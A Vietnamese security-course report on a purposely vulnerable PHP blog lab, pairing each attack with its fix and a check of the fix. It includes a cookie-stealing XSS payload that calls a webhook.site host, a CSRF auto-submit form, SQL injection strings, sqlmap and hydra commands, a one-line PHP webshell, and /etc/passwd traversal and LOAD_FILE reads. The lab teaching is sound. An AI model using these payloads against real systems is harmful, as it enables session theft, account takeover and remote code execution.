# NỘI DUNG BÁO CÁO — PHẦN AN TOÀN ỨNG DỤNG WEB

> Dự án: Blog "Góc nhỏ" (PHP 8 + Apache + MySQL 8.4, chạy bằng Docker).
> Mỗi lỗ hổng được xây dựng theo cặp **hai chế độ**: `vulnerable` (CÓ LỖI) và `fixed` (ĐÃ VÁ),
> chuyển đổi bằng biến môi trường `APP_MODE` (hàm `Lab::isVulnerable()` trong mã nguồn).
> Nhờ đó có thể tấn công thành công ở chế độ CÓ LỖI, rồi bật chế độ ĐÃ VÁ và thực hiện lại
> đúng thao tác đó để chứng minh biện pháp phòng thủ hiệu quả.

---

## 0. Môi trường và công cụ demo

| Thành phần | Mô tả |
|---|---|
| Ứng dụng nạn nhân | `http://192.168.50.1:8080` (máy host dùng được cả `http://localhost:8080`) |
| Máy chủ của kẻ tấn công | `http://192.168.50.1:8088` (nginx, phục vụ trang CSRF độc hại) |
| Máy tấn công | Kali Linux (sqlmap, hydra), Burp Suite Community |
| Kênh rò dữ liệu ngoài luồng (OOB) | webhook.site — hứng cookie bị đánh cắp qua XSS |
| Chuyển chế độ | `APP_MODE=vulnerable` / `APP_MODE=fixed` → `docker compose up -d --force-recreate app` |

Năm tài khoản mẫu: `admin` (quản trị), `bien`, `minh`, `ngoc` (tác giả), `lan` (người dùng).

**Cách trình bày mỗi lỗ hổng:** (1) Lý thuyết → (2) Điểm yếu trong ứng dụng → (3) Kịch bản tấn công & demo → (4) Nguyên nhân gốc (root cause) trong mã → (5) Nguyên tắc khắc phục → (6) Sửa cụ thể trong mã → (7) Kiểm chứng sau khi vá.

---

# W1 — Stored XSS (Cross-Site Scripting lưu trữ) + Đánh cắp phiên

## 1.1. Lý thuyết
XSS là lỗ hổng cho phép kẻ tấn công **chèn mã JavaScript** vào trang web để trình duyệt của nạn nhân thực thi trong ngữ cảnh (origin) của trang đó. **Stored XSS** là biến thể nguy hiểm nhất: payload được **lưu vĩnh viễn** trong cơ sở dữ liệu (ở đây là bình luận bài viết) và **tự động bật cho mọi người xem** bài viết, không cần dụ nạn nhân bấm link. Khi mã chạy, nó có toàn quyền trong trang: đọc DOM, thao tác giao diện, và đặc biệt là **đọc cookie phiên** nếu cookie không được bảo vệ.

## 1.2. Điểm yếu trong ứng dụng
Chức năng **bình luận** (`/comment`) nhận nội dung người dùng, lưu vào bảng `comments`, rồi hiển thị lại ở trang bài viết (`/post?id=`).

## 1.3. Kịch bản tấn công & demo
1. Đăng nhập một tài khoản thường, vào bài viết, thử payload cơ bản trong ô bình luận:
   ```html
   <script>alert(1)</script>
   ```
2. Payload thật để **đánh cắp cookie** (vượt được bộ lọc cắt `<script>` vì dùng thẻ `<img>`):
   ```html
   <img src=x onerror="new Image().src='https://webhook.site/8eb68dc8-51fd-46c3-840b-acb8574455a7/steal?c='+encodeURIComponent(document.cookie)">
   ```
3. Bình luận được lưu lại. **Bất kỳ ai mở bài viết** (kể cả admin) đều khiến `onerror` chạy, gửi cookie về webhook.site.
4. Kết quả trên webhook.site: một request `GET /steal?c=ATUDBLOG_SID=cad95da875823a4600ee478d0221fe0f` — **cookie phiên của nạn nhân đã bị lấy**.
5. Kẻ tấn công nạp cookie này vào trình duyệt của mình → **chiếm phiên (session hijacking)**, truy cập dưới danh nghĩa nạn nhân mà không cần mật khẩu.

## 1.4. Nguyên nhân gốc (root cause)
Có **ba lỗi kết hợp** trong chế độ CÓ LỖI:

**(a) Lọc đầu vào theo "danh sách đen" ngây thơ** — chỉ cắt thẻ `<script>`, bỏ sót mọi vector khác (`onerror`, `onload`, `<svg>`…):
```php
// app/src/Controllers/PostController.php  (comment())
if (Lab::isVulnerable()) {
    $body = Security::stripScriptTags($body);   // chỉ xoá <script>...</script>
}
```
```php
// app/src/Core/Security.php — stripScriptTags()
$value = preg_replace('#<\s*script\b[^>]*>.*?<\s*/\s*script\s*>#is', '', $value) ?? $value;
return preg_replace('#<\s*/?\s*script\b[^>]*>#i', '', $value) ?? $value;
```

**(b) Kết xuất ra HTML không mã hóa** — lưu sao in vậy:
```php
// app/views/post.php  (chế độ CÓ LỖI)
<?= $comment['body'] ?>     // in thẳng, trình duyệt hiểu là HTML/JS
```

**(c) Cookie phiên không có cờ `HttpOnly`** → JavaScript đọc được `document.cookie`:
```php
// app/src/Core/Session.php
'httponly' => !$vulnerable,          // vulnerable => false => JS đọc được cookie
'samesite' => $vulnerable ? 'Lax' : 'Strict',
```

## 1.5. Nguyên tắc khắc phục
- **Mã hóa đầu ra (output encoding)** theo ngữ cảnh — đây là biện pháp gốc, thay cho việc lọc danh sách đen.
- Bật **cờ cookie** `HttpOnly` (và `SameSite`) để JS không đọc được cookie phiên.
- Thêm **Content-Security-Policy (CSP)** chặn thực thi script nội tuyến/ngoài luồng.

## 1.6. Sửa cụ thể trong mã
**(a) Kết xuất có mã hóa** bằng `htmlspecialchars` (hàm `e()`), không còn lọc danh sách đen:
```php
// app/views/post.php  (chế độ ĐÃ VÁ)
<?= nl2br(e($comment['body'])) ?>   // < > " & bị đổi thành thực thể HTML
```
→ `<img src=x onerror=...>` hiển thị thành **văn bản** `&lt;img ...&gt;`, không chạy.

**(b) Khóa cookie khỏi JavaScript:**
```php
'httponly' => true,       // fixed
'samesite' => 'Strict',   // fixed
```

**(c) Gửi CSP (phòng thủ nhiều lớp):**
```php
// app/src/Core/Security.php — sendHeaders() (chế độ ĐÃ VÁ)
header("Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'; ...");
```

## 1.7. Kiểm chứng sau khi vá
Dán lại đúng payload `<img ... onerror=...>` vào bình luận và mở bài viết: payload **hiển thị dưới dạng chữ**, không có request nào gửi về webhook.site; `document.cookie` cũng không còn chứa `ATUDBLOG_SID` (do `HttpOnly`). → XSS bị vô hiệu.

---

# W2 — Reflected XSS (XSS phản xạ)

## 2.1. Lý thuyết
Reflected XSS xảy ra khi dữ liệu từ **request (thường là tham số URL)** được **phản chiếu ngay** vào trang trả về mà không mã hóa. Khác với Stored, payload nằm trong **đường link**; kẻ tấn công phải **dụ nạn nhân bấm link** (phishing). Khi nạn nhân mở link, mã chạy trong phiên của họ.

## 2.2. Điểm yếu trong ứng dụng
Chức năng **tìm kiếm** (`/search?q=`) in lại từ khóa người dùng ra tiêu đề kết quả ("Kết quả cho: …").

## 2.3. Kịch bản tấn công & demo
1. Kẻ tấn công tạo link phishing chứa payload trong tham số `q`:
   ```
   http://192.168.50.1:8080/search?q=<img src=x onerror="new Image().src='https://webhook.site/8eb68dc8-.../steal?c='+encodeURIComponent(document.cookie)">
   ```
2. Gửi link cho nạn nhân (chat, email…). Khi nạn nhân **đang đăng nhập** bấm vào link:
3. Từ khóa được phản chiếu thẳng vào HTML tiêu đề → thẻ `<img>` lỗi → `onerror` chạy → cookie gửi về webhook.site (`ATUDBLOG_SID=cad95da875823a...`).

> Ghi chú: do trang tìm kiếm **đồng thời** dính SQLi (xem W4), payload còn làm lộ thông báo lỗi SQL; nhưng phần `<img onerror>` phản chiếu ở tiêu đề vẫn thực thi và đánh cắp cookie thành công.

## 2.4. Nguyên nhân gốc
Từ khóa được in ra sau khi chỉ qua bộ lọc danh sách đen (cắt `<script>`), **không mã hóa HTML**:
```php
// app/views/search.php
<h2>Kết quả cho: <?= Lab::isVulnerable() ? Security::stripScriptTags($q) : e($q) ?></h2>
```
Ở nhánh `vulnerable`, `stripScriptTags` không chặn `<img onerror>`.

## 2.5. Nguyên tắc khắc phục
Giống W1: **mã hóa đầu ra** theo ngữ cảnh HTML + CSP.

## 2.6. Sửa cụ thể trong mã
```php
// app/views/search.php  (chế độ ĐÃ VÁ)
<h2>Kết quả cho: <?= e($q) ?></h2>   // htmlspecialchars
```
Kèm CSP `script-src 'self'` như W1.

## 2.7. Kiểm chứng sau khi vá
Mở lại chính link phishing: từ khóa hiện ra dưới dạng chữ `<img src=x onerror=...>`, không phát sinh request tới webhook.site.

---

# W3 — CSRF (Cross-Site Request Forgery) → Chiếm tài khoản

## 3.1. Lý thuyết
CSRF lợi dụng việc **trình duyệt tự động gửi cookie** của nạn nhân theo mọi request tới ứng dụng. Kẻ tấn công dựng một trang web độc; khi nạn nhân (đang đăng nhập) mở trang đó, trang **tự gửi một request thay đổi trạng thái** (đổi email, đổi mật khẩu…) tới ứng dụng. Vì request mang cookie hợp lệ, máy chủ tưởng là thao tác chính chủ.

## 3.2. Điểm yếu trong ứng dụng
Chức năng **đổi email** (`POST /account/email`). Email là địa chỉ khôi phục mật khẩu → đổi được email đồng nghĩa với **chiếm tài khoản** (sau đó dùng "quên mật khẩu").

## 3.3. Kịch bản tấn công & demo
1. Kẻ tấn công đặt trên máy chủ của mình (`http://192.168.50.1:8088`) một trang HTML tự động gửi form:
   ```html
   <form action="http://192.168.50.1:8080/account/email" method="POST">
     <input type="hidden" name="email" value="chiem-tai-khoan@evil.example">
   </form>
   <script>document.forms[0].submit();</script>
   ```
2. Dụ nạn nhân (ví dụ `bien`, đang đăng nhập) mở link `http://192.168.50.1:8088`.
3. Trình duyệt nạn nhân tự POST sang `/account/email`, **kèm cookie `ATUDBLOG_SID`** của nạn nhân.
4. Bắt bằng Burp: request có `Origin/Referer: http://192.168.50.1:8088` (khác site), máy chủ vẫn trả **302**, và trang tài khoản của `bien` hiển thị *"Đã cập nhật địa chỉ email"* với email mới `chiem-tai-khoan@evil.example`.
5. Kẻ tấn công dùng chức năng khôi phục mật khẩu qua email mới → **chiếm hoàn toàn tài khoản**.

## 3.4. Nguyên nhân gốc
Hành động thay đổi trạng thái **không kiểm tra CSRF token** và cookie dùng `SameSite=Lax` (vẫn gửi trong một số điều hướng cross-site):
```php
// app/src/Controllers/AccountController.php  (updateEmail())
if (!Lab::isVulnerable()) {
    Csrf::requireValid($_POST['_csrf'] ?? null);   // chế độ CÓ LỖI BỎ QUA bước này
}
```

## 3.5. Nguyên tắc khắc phục
- **CSRF token theo phiên** (synchronizer token): mỗi form kèm token bí mật, máy chủ đối chiếu; trang của kẻ tấn công không thể biết token.
- Đặt cookie **`SameSite=Strict`** để trình duyệt không gửi cookie trong request khởi nguồn từ site khác.

## 3.6. Sửa cụ thể trong mã
```php
// Chế độ ĐÃ VÁ: luôn kiểm tra token trước khi đổi email/mật khẩu
Csrf::requireValid($_POST['_csrf'] ?? null);
```
Form luôn nhúng token: `<?= Csrf::field() ?>`. Kèm cookie `SameSite=Strict` (mục W1).

## 3.7. Kiểm chứng sau khi vá
Mở lại trang tấn công `:8088`: request POST thiếu token hợp lệ → máy chủ trả **lỗi** (từ chối), email **không đổi**. Trang chính chủ vẫn đổi được vì form mang token đúng.

---

# W4 — SQL Injection (Chèn mã SQL)

## 4.1. Lý thuyết
SQL Injection xảy ra khi ứng dụng **ghép trực tiếp dữ liệu người dùng vào câu lệnh SQL**. Kẻ tấn công chèn ký tự/điều kiện SQL để **thay đổi ý nghĩa truy vấn**: bỏ qua đăng nhập, đọc dữ liệu ngoài phạm vi (hash mật khẩu, bảng khác), thậm chí trích toàn bộ CSDL.

## 4.2. Điểm yếu trong ứng dụng
Hai nơi: **form đăng nhập** (`/login`) và **ô tìm kiếm** (`/search?q=`).

## 4.3. Kịch bản tấn công & demo
**(a) Vượt qua đăng nhập (authentication bypass):**
Nhập ở ô Tên đăng nhập:
```
admin' or '1'='1
```
(hoặc `admin' -- ` để chú thích bỏ phần kiểm tra mật khẩu) → đăng nhập được với quyền `admin` mà không cần mật khẩu.

**(b) Khai thác tự động bằng sqlmap trên tham số `q`:**
```bash
# Phát hiện lỗ hổng
sqlmap -u "http://192.168.50.1:8080/search?q=test" -p q --batch --dbms=mysql
# Liệt kê các database
sqlmap -u "http://192.168.50.1:8080/search?q=test" -p q --batch --dbms=mysql --dbs
# Liệt kê bảng trong atud_blog
sqlmap -u "http://192.168.50.1:8080/search?q=test" -p q --batch --dbms=mysql -D atud_blog --tables
```
Kết quả: sqlmap xác định **back-end là MySQL ≥ 8.0** với các kỹ thuật **error-based, time-based blind, UNION query (8 cột)**; liệt kê được 3 database (`atud_blog`, `information_schema`, `performance_schema`) và **7 bảng** của `atud_blog`: `audit_log, comments, login_attempts, password_reset_tokens, posts, uploads, users`. Từ đây có thể dump bảng `users` (lấy hash mật khẩu).

## 4.4. Nguyên nhân gốc
Truy vấn **ghép chuỗi**:
```php
// app/src/Controllers/AuthController.php  (login(), chế độ CÓ LỖI)
$query = "SELECT id, username, email, role, is_active FROM users
          WHERE username = '{$username}' AND password_legacy = MD5('{$password}') AND is_active = 1 LIMIT 1";
$user = Database::pdo()->query($query)->fetch();
```
```php
// app/src/Controllers/PostController.php  (search(), chế độ CÓ LỖI)
$sql = "SELECT ... FROM posts p JOIN users u ON u.id = p.author_id
        WHERE p.status = 'published' AND p.title LIKE '%{$q}%'";   // 8 cột -> UNION được
```
Thông báo lỗi SQL còn bị **lộ ra ngoài** giúp kẻ tấn công dò cấu trúc.

## 4.5. Nguyên tắc khắc phục
**Truy vấn tham số hóa (prepared statement)**: tách lệnh SQL khỏi dữ liệu — dữ liệu người dùng luôn được coi là **giá trị**, không bao giờ là cú pháp SQL. Kèm: không lộ lỗi SQL chi tiết, xác thực bằng **băm mật khẩu bcrypt** thay cho cột `password_legacy` (MD5).

## 4.6. Sửa cụ thể trong mã
```php
// AuthController.php (login(), ĐÃ VÁ) — tham số hóa + password_verify (bcrypt)
$candidate = Database::one(
    'SELECT id, username, email, role, is_active, password_hash FROM users WHERE username = ? LIMIT 1',
    [$username]
);
if ($candidate !== null && (int)$candidate['is_active'] === 1
    && password_verify($password, (string)$candidate['password_hash'])) {
    $user = $candidate;
}
```
```php
// PostController.php (search(), ĐÃ VÁ) — tham số hóa
$posts = Database::all(
    "SELECT ... WHERE p.status='published' AND (p.title LIKE ? OR p.summary LIKE ? OR p.body LIKE ?) LIMIT 20",
    ['%'.$q.'%', '%'.$q.'%', '%'.$q.'%']
);
```

## 4.7. Kiểm chứng sau khi vá
- Nhập `admin' or '1'='1` → **không** đăng nhập được.
- Chạy lại sqlmap: báo *"parameter 'q' does not seem to be injectable"* và phát hiện **HTTP 400** (do giới hạn độ dài từ khóa ở bản vá). → SQLi bị chặn.

> Liên hệ phòng thủ nhiều lớp: ngay cả khi còn SQLi, tài khoản CSDL `atud_app` chỉ có quyền tối thiểu (xem phần D3/D7) nên sqlmap cũng báo *"command denied"* — thiệt hại bị giới hạn.

---

# W5 — Brute force (Dò mật khẩu) & Chính sách mật khẩu

## 5.1. Lý thuyết
Brute force là việc **thử rất nhiều mật khẩu** (thường từ từ điển mật khẩu phổ biến) cho tới khi trúng. Thành công khi: (a) mật khẩu **yếu/phổ biến**, và (b) ứng dụng **không giới hạn số lần thử**.

## 5.2. Điểm yếu trong ứng dụng
Form đăng nhập `/login` — ở chế độ CÓ LỖI không khóa tài khoản và cho phép đặt mật khẩu yếu.

## 5.3. Kịch bản tấn công & demo
Dùng **hydra** với từ điển `10k-most-common.txt`:
```bash
hydra -l chi -P /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt \
      192.168.50.1 -s 8080 \
      http-post-form "/login:username=^USER^&password=^PASS^&_csrf=x:F=alert-error" -t 4
```
Tốc độ ~1000 lần/phút, sau vài nghìn lần thử hydra **tìm ra mật khẩu**:
```
[8080][http-post-form] host: 192.168.50.1   login: chi   password: 1q2w3e4r5t
```
→ Đăng nhập được tài khoản `chi` vì mật khẩu yếu và máy chủ không khóa.

## 5.4. Nguyên nhân gốc
```php
// app/src/Controllers/AuthController.php
if (!Lab::isVulnerable() && LoginThrottle::isLocked($username, $ip)) { ... }  // CÓ LỖI: bỏ khóa
```
```php
// app/src/Core/Validator.php — password()
if (Lab::isVulnerable()) {
    return strlen($value) >= 6 && strlen($value) <= 128;   // CÓ LỖI: cho phép mật khẩu yếu
}
```

## 5.5. Nguyên tắc khắc phục
- **Giới hạn/khóa đăng nhập** sau N lần sai (rate-limiting + lockout, lưu ở bảng `login_attempts`).
- **Chính sách mật khẩu mạnh** — đây là biện pháp *gốc*: mật khẩu mạnh gần như không nằm trong từ điển, đồng thời giảm phụ thuộc vào cơ chế khóa (vốn có **rủi ro DoS** — kẻ xấu cố tình nhập sai để khóa tài khoản người khác).
- Yêu cầu **CSRF token** ở form đăng nhập → chặn script tự động.

## 5.6. Sửa cụ thể trong mã
```php
// AuthController.php (ĐÃ VÁ): khóa sau nhiều lần sai -> HTTP 429
if (LoginThrottle::isLocked($username, $ip)) {
    http_response_code(429);  // "Tài khoản đang tạm khóa ... thử lại sau N phút"
    ...
}
```
```php
// Validator.php (ĐÃ VÁ): mật khẩu mạnh
public static function strongPassword(string $value): bool {
    $len = strlen($value);
    if ($len < 12 || $len > 128) return false;           // tối thiểu 12 ký tự
    $classes = preg_match('/[a-z]/',$v)+preg_match('/[A-Z]/',$v)
             + preg_match('/[0-9]/',$v)+preg_match('/[^A-Za-z0-9]/',$v);
    if ($classes < 3) return false;                      // >= 3/4 nhóm ký tự
    // chặn cụm phổ biến: password, 123456, qwerty, admin, matkhau, ...
}
```

## 5.7. Kiểm chứng sau khi vá
- Chạy lại hydra/sqlmap trên `/login`: sau vài lần sai, máy chủ trả **403/429** liên tục (bị khóa + yêu cầu CSRF) → tool không dò được.
- Đăng ký/đổi mật khẩu yếu bị **từ chối** ngay ở bước nhập liệu (ví dụ 3 ký tự → báo lỗi độ dài).

---

# W6 — Unrestricted File Upload → Webshell → RCE

## 6.1. Lý thuyết
Nếu ứng dụng cho tải lên tệp **mà không kiểm tra loại/đuôi** và **lưu trong thư mục web (webroot)**, kẻ tấn công có thể tải lên một tệp `.php` chứa mã (webshell). Khi truy cập tệp đó qua URL, **Apache sẽ thực thi mã PHP** → kẻ tấn công chạy lệnh tùy ý trên máy chủ (**RCE — Remote Code Execution**), mức độ nghiêm trọng cao nhất.

## 6.2. Điểm yếu trong ứng dụng
Chức năng **tải tệp** (`POST /files/upload`) và trang danh sách tệp (`/files`).

## 6.3. Kịch bản tấn công & demo
1. Tạo webshell `shell.php`:
   ```php
   <?php system($_GET["cmd"]); ?>
   ```
2. Tải lên (dùng Burp để chỉnh): phần tệp đặt `filename="shell.php"`, giả `Content-Type: image/png`, thân là mã PHP, kèm `is_public=1`. Máy chủ trả **302** (nhận tệp thành công — giả mạo Content-Type không bị phát hiện).
3. Truy cập trực tiếp và **chạy lệnh**:
   ```
   http://192.168.50.1:8080/uploads/shell.php?cmd=id
   ```
   Kết quả: `uid=33(www-data) gid=33(www-data) groups=33(www-data)` → **đã thực thi lệnh trên máy chủ**. Có thể chạy tiếp `uname -a`, đọc file, v.v.

## 6.4. Nguyên nhân gốc
```php
// app/src/Controllers/FileController.php  (upload(), chế độ CÓ LỖI)
// KHÔNG kiểm tra kiểu/đuôi, GIỮ NGUYÊN tên gốc (kể cả .php),
// và lưu vào thư mục NẰM TRONG webroot => Apache thực thi .php => RCE
$stored  = preg_replace('/[^A-Za-z0-9._-]/', '_', $original);  // vẫn là shell.php
$destDir = PUBLIC_UPLOAD_PATH;                                 // /public/uploads (webroot)
```

## 6.5. Nguyên tắc khắc phục
- **Kiểm tra kiểu MIME thực tế** (đọc nội dung bằng `finfo`, không tin `Content-Type` do client gửi) theo **danh sách trắng**.
- **Đổi tên ngẫu nhiên** + gán đuôi an toàn (loại bỏ `.php`).
- **Lưu ngoài webroot**, chỉ phục vụ qua trình tải xuống có kiểm soát (không để Apache chạy).

## 6.6. Sửa cụ thể trong mã
```php
// FileController.php (upload(), ĐÃ VÁ)
$finfo = new finfo(FILEINFO_MIME_TYPE);
$mime  = $finfo->file($tmp);                       // kiểu THẬT theo nội dung
if (!isset(self::ALLOWED[$mime])) {                // whitelist: txt, png, jpeg, pdf
    flash('error', 'Định dạng tệp không được phép...'); redirect('/files');
}
$stored  = bin2hex(random_bytes(16)) . '.' . self::ALLOWED[$mime];  // tên ngẫu nhiên
$destDir = UPLOAD_PATH;                             // NGOÀI webroot (storage/uploads)
```

## 6.7. Kiểm chứng sau khi vá
Tải lại `shell.php`: máy chủ **từ chối** với thông báo *"Định dạng tệp không được phép"* (vì `finfo` nhận ra là `text/x-php`), tệp không được lưu, và `GET /uploads/shell.php` trả **404** → không thực thi được. Tệp hợp lệ (txt/png/pdf) vẫn tải lên và tải xuống bình thường qua `/download?id=`.

---

# W7 — Path Traversal (Duyệt đường dẫn khi tải tệp)

## 7.1. Lý thuyết
Path Traversal (còn gọi Directory Traversal) xảy ra khi ứng dụng dùng **đầu vào người dùng để tạo đường dẫn tệp** mà không kiểm soát. Bằng cách chèn chuỗi `../`, kẻ tấn công **đi ngược ra ngoài thư mục cho phép** để đọc các tệp nhạy cảm của hệ thống (ví dụ `/etc/passwd`, tệp cấu hình chứa bí mật).

## 7.2. Điểm yếu trong ứng dụng
Liên kết **"Tải xuống"** ở trang `/files` dùng tham số `?file=<tên tệp>` (ví dụ `/download?file=anh-mau.png`).

## 7.3. Kịch bản tấn công & demo
1. Bấm link tải xuống hợp lệ (quan sát tham số):
   ```
   http://192.168.50.1:8080/download?file=anh-mau.png     → HTTP 200 (tải đúng tệp)
   ```
2. **Sửa tham số `file`** ngay trên URL để đi ngược ra ngoài:
   ```
   http://192.168.50.1:8080/download?file=../../../../../etc/passwd
   ```
   Kết quả: HTTP 200, tải về nội dung `/etc/passwd`:
   ```
   root:x:0:0:root:/root:/bin/bash
   daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
   www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
   ...
   ```
   → đọc được tệp hệ thống ngoài phạm vi, chỉ bằng việc đổi giá trị trên một liên kết hợp lệ.

## 7.4. Nguyên nhân gốc
```php
// app/src/Controllers/FileController.php  (download(), chế độ CÓ LỖI)
$relative = (string) $_GET['file'];
$path = PUBLIC_UPLOAD_PATH . '/' . $relative;   // ghép thẳng, KHÔNG lọc "../"
if (is_file($path)) { $this->stream($path, basename($relative), ...); }
```

## 7.5. Nguyên tắc khắc phục
- Không nhận đường dẫn/tên tệp tùy ý; chỉ nhận **mã tệp (`?id=`)** và tra trong CSDL.
- **Chuẩn hóa `realpath`** và kiểm tra đường dẫn thật phải **nằm trong thư mục cho phép** (chống `../`).

## 7.6. Sửa cụ thể trong mã
```php
// download() (ĐÃ VÁ): tham số ?file= bị từ chối
if (!Lab::isVulnerable() && isset($_GET['file'])) {
    http_response_code(400); /* "Tệp không tồn tại hoặc không hợp lệ." */ return;
}
// Chỉ nhận ?id=, tra DB rồi giam trong thư mục bằng realpath:
$base = realpath(UPLOAD_PATH);
$path = realpath(UPLOAD_PATH . '/' . basename((string)$upload['stored_name']));
if ($base === false || $path === false || !str_starts_with($path, $base . DIRECTORY_SEPARATOR)) {
    View::notFound('Tệp không tồn tại trên máy chủ.'); return;
}
```

## 7.7. Kiểm chứng sau khi vá
- `/download?file=anh-mau.png` và `/download?file=../../../../../etc/passwd` đều trả **400** (tham số `file` bị từ chối).
- Tải tệp hợp lệ qua `/download?id=1` vẫn hoạt động; mọi mưu toan `../` bị `realpath` chặn.

---

# TỔNG KẾT PHẦN WEB

| Mã | Lỗ hổng | Tài sản/tác động khi khai thác | Biện pháp vá cốt lõi |
|---|---|---|---|
| W1 | Stored XSS | Đánh cắp cookie phiên → chiếm phiên | Mã hóa đầu ra + `HttpOnly`/`SameSite` + CSP |
| W2 | Reflected XSS | Đánh cắp cookie qua link phishing | Mã hóa đầu ra + CSP |
| W3 | CSRF | Đổi email → chiếm tài khoản | CSRF token + `SameSite=Strict` |
| W4 | SQL Injection | Vượt đăng nhập, trích CSDL (sqlmap) | Truy vấn tham số hóa + bcrypt |
| W5 | Brute force | Dò ra mật khẩu yếu (hydra) | Khóa đăng nhập + mật khẩu mạnh + CSRF |
| W6 | Unrestricted Upload | Webshell → RCE (`uid=www-data`) | Kiểm MIME whitelist + đổi tên + lưu ngoài webroot |
| W7 | Path Traversal | Đọc `/etc/passwd`, file bí mật | Dùng `?id=` + `realpath` giới hạn thư mục |

**Thông điệp xuyên suốt:** mỗi lỗ hổng đều bắt nguồn từ việc **tin tưởng dữ liệu người dùng** (ghép vào HTML/SQL/đường dẫn, hoặc không kiểm tra loại tệp). Biện pháp vá đều theo nguyên tắc **"coi mọi đầu vào là không đáng tin"**: mã hóa/tham số hóa khi dùng, kiểm tra theo danh sách trắng, và áp dụng phòng thủ nhiều lớp (cookie flags, CSP, CSRF token, quyền tối thiểu ở tầng CSDL).

---
---

# PHẦN AN TOÀN CƠ SỞ DỮ LIỆU (D1–D10)

## Giới thiệu
Phần CSDL kiểm tra 10 nhóm **nguy cơ/lỗ hổng an toàn cơ sở dữ liệu** phổ biến đối với một DBMS (ở đây là **MySQL 8.4**). Khác với phần Web (có công tắc `vulnerable`/`fixed`), các biện pháp an toàn CSDL được **cấu hình cố định (hardening)** trong `docker/mysql/conf.d/lab.cnf`, tập lệnh khởi tạo và việc cấp quyền. Vì vậy cách demo là **dùng dòng lệnh để chứng minh CSDL đã được rào chắn**: chạy lệnh và quan sát MySQL **từ chối** (trả `ERROR 10xx`) hoặc trả về giá trị an toàn. Lỗ hổng "chạy" được rõ nhất là **D2 – SQL Injection**, gắn với kịch bản W4 ở tầng ứng dụng.

**Chuẩn bị (Git Bash, trong thư mục `atud-blog`):**
```bash
# RUN: chạy bằng root (xem cấu hình). APP: chạy bằng atud_app (chứng minh bị chặn)
RUN(){ docker compose exec -T db sh -c "mysql -uroot -p\"\$MYSQL_ROOT_PASSWORD\" atud_blog $1" 2>&1 | grep -v Warning; }
PW=$(docker compose exec -T app printenv DB_PASSWORD | tr -d '\r'); \
APP(){ docker compose exec -T db sh -c "mysql -uatud_app -p'$PW' atud_blog $1" 2>&1 | grep -v Warning; }
```

---

## D1 — Mật khẩu mặc định và mật khẩu yếu
**Lý thuyết:** DBMS mới cài thường có tài khoản mặc định/ẩn danh hoặc mật khẩu yếu; nếu không xử lý, kẻ tấn công đăng nhập trực tiếp vào CSDL.

**Demo:**
```bash
RUN "-e \"SELECT user, host, plugin FROM mysql.user ORDER BY user;\""
```
Kết quả: chỉ có `atud_app@%` và `root` (localhost/%), tất cả dùng cơ chế `caching_sha2_password`; **không có tài khoản ẩn danh** (`user=''`). Thử kết nối với mật khẩu sai/yếu cho tài khoản `atud_app` → `ERROR 1045 (28000): Access denied`.

**Biện pháp:** đặt mật khẩu mạnh cho tài khoản CSDL (cấp qua biến môi trường/`.env`, không nhúng trong mã), loại bỏ tài khoản ẩn danh, ứng dụng kết nối bằng `atud_app` chứ không phải `root`.

---

## D2 — SQL Injection tại tầng DBMS
**Lý thuyết:** xem W4. Ở đây minh họa bản chất ngữ nghĩa SQL khi câu lệnh bị ghép chuỗi.

**Demo (truy vấn ghép chuỗi trả về mọi tài khoản):**
```bash
RUN "-e \"SELECT id, username, role FROM users WHERE username='' OR '1'='1' -- ';\""
```
Kết quả: trả về **cả 5 tài khoản** (admin, bien, minh, ngoc, lan) — điều kiện `OR '1'='1'` luôn đúng. Trên ứng dụng, tương đương việc nhập `admin' or '1'='1` ở ô đăng nhập (W4) và dùng **sqlmap** để trích CSDL.

**Biện pháp (đã áp dụng ở tầng ứng dụng):** truy vấn tham số hóa (prepared statement) — xem W4 mục 4.6.

---

## D3 — Quyền tài khoản/nhóm quá mức (Excessive Privileges)
**Lý thuyết:** nếu tài khoản ứng dụng có quyền rộng (gần `root`), một lỗ hổng ở tầng web (như SQLi) sẽ leo thành toàn quyền CSDL. Nguyên tắc chống lại là **đặc quyền tối thiểu (least privilege)**.

**Demo:**
```bash
RUN "-e \"SHOW GRANTS FOR 'atud_app'@'%';\""
```
Kết quả:
```
GRANT USAGE ON *.* TO `atud_app`@`%`
GRANT SELECT, INSERT, UPDATE, DELETE ON `atud_blog`.* TO `atud_app`@`%`
```
→ tài khoản ứng dụng **chỉ có 4 quyền CRUD** trên đúng database `atud_blog`, **không có** quyền quản trị (DDL, cấp quyền, FILE…).

**Biện pháp:** cấp quyền tối thiểu đúng nghiệp vụ; mọi thao tác quản trị dành cho tài khoản riêng.

---

## D4 & D8 — Tính năng không cần thiết & Chống từ chối dịch vụ (DoS)
**Lý thuyết:** (D4) các tính năng DBMS không dùng (ví dụ `local_infile`, X Protocol, `general_log`) làm tăng bề mặt tấn công → nên tắt. (D8) cần **giới hạn tài nguyên** để một truy vấn/kết nối độc hại không làm cạn kiệt máy chủ.

**Demo:**
```bash
RUN "-e \"SHOW VARIABLES WHERE Variable_name IN ('local_infile','max_connections','max_execution_time','general_log');\""
```
Kết quả:
```
general_log         OFF      -- tắt ghi log truy vấn (D4)
local_infile        OFF      -- chặn đọc file cục bộ qua LOAD DATA (D4)
max_connections     40       -- giới hạn số kết nối (D8)
max_execution_time  2000     -- cắt truy vấn chạy quá 2000 ms (D8)
```

**Biện pháp:** tắt tính năng thừa, bật `sql_mode` nghiêm ngặt, đặt giới hạn kết nối/thời gian truy vấn trong `lab.cnf`.

---

## D7 — Leo thang đặc quyền (Privilege Escalation)
**Lý thuyết:** kiểm chứng rằng dù chiếm được tài khoản `atud_app`, kẻ tấn công **không** thể thực hiện các thao tác nguy hiểm.

**Demo (đăng nhập bằng `atud_app`):**
```bash
APP "-e \"SELECT user FROM mysql.user;\""        # đọc bảng hệ thống
APP "-e \"SELECT LOAD_FILE('/etc/passwd');\""    # đọc file hệ thống
APP "-e \"DROP TABLE comments;\""                # xoá bảng
```
Kết quả — **tất cả bị từ chối**:
```
ERROR 1142 (42000): SELECT command denied to user 'atud_app'@'localhost' for table 'user'
LOAD_FILE('/etc/passwd') → NULL        (không có quyền FILE)
ERROR 1142 (42000): DROP command denied to user 'atud_app'@'localhost' for table 'comments'
```
(Thử thêm `CREATE USER`/`CREATE DATABASE` → `ERROR 1227`/`1044`.)

